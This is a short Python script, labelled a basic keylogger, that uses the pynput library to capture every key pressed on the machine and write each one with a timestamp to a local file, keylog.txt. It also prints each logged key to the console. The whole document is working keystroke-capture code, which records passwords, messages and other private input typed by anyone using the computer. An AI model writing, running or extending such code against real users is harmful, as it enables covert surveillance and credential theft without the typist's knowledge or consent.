import os
from pynput import keyboard
from datetime import datetime

# Log file path
LOG_FILE = 'keylog.txt'

def on_press(key):
    try:
        # Get timestamp
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        # Handle special keys
        key_str = str(key).replace('Key.', '')
        if hasattr(key, 'char') and key.char:
            key_str = key.char
        elif key_str == 'space':
            key_str = ' '
        elif key_str == 'enter':
            key_str = '[ENTER]'
        elif key_str == 'backspace':
            key_str = '[BACKSPACE]'
        elif key_str == 'tab':
            key_str = '[TAB]'
        elif key_str == 'shift' or key_str == 'ctrl' or key_str == 'alt':
            return  # Ignore modifier keys alone
        
        # Write to log
        with open(LOG_FILE, 'a') as f:
            f.write(f'[{timestamp}] {key_str}\n')
        print(f'Logged: {key_str}')  # For console feedback
    except Exception as e:
        print(f'Error: {e}')

def main():
    print('Basic Keylogger started. Logs to keylog.txt')
    print('Stop with Ctrl+C')
    
    # Ensure log file exists
    if not os.path.exists(LOG_FILE):
        open(LOG_FILE, 'w').close()
    
    # Start listener
    with keyboard.Listener(on_press=on_press) as listener:
        try:
            listener.join()
        except KeyboardInterrupt:
            print('\\nKeylogger stopped.')

if __name__ == '__main__':
    main()

